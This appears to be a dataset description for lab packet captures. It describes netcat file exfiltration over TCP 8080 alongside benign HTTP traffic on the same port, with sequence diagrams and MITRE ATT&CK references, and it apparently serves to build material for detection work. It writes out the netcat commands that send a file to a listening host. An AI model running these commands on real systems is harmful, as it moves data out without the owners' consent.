# Mechanism — ncexfil

Who is who: 198.51.100.130 = lab server (victim: OpenSSH/Dropbear, vsftpd or the Metasploit FTP reimplementation, tftpd-hpa, snmpd, BIND 9, HTTP 80/8080 or netcat 8080); 198.51.100.140 = client/attacker (generator).

Plaintext file exfiltration to TCP 8080 with netcat, plus normal HTTP on the same port.

```mermaid
sequenceDiagram
  participant G as generator 198.51.100.140
  participant V as victim 198.51.100.130
  G->>V: TCP 8080 (raw stream / HTTP) requests (mode-specific, see below)
  V-->>G: real server replies
```

Method: nc -l -p 8080 on the receiving host, nc -N host 8080 < file on the sender (dataset row: "Exfiltrate a plaintext file ... TCP port 8080 using Netcat").

## nc-exfil.pcap

netcat sends a 41-line fake plaintext file (CONFIDENTIAL header, fake employee rows) to TCP 8080, no application framing.

```mermaid
sequenceDiagram
  participant G as generator
  participant V as victim
  G->>V: nc-exfil
  V-->>G: replies
```

## http-8080.pcap

three HTTP GETs to a Python http.server on TCP 8080.

```mermaid
sequenceDiagram
  participant G as generator
  participant V as victim
  G->>V: http-8080
  V-->>G: replies
```

## References

- T1011: https://attack.mitre.org/techniques/T1011/
- T1048.003: https://attack.mitre.org/techniques/T1048/003/
- T1571: https://attack.mitre.org/techniques/T1571/
- Metasploit Framework 6.4.0 (commit b461f08ba3814614508938451552cffc33ac3c68): https://github.com/rapid7/metasploit-framework/tree/6.4.0
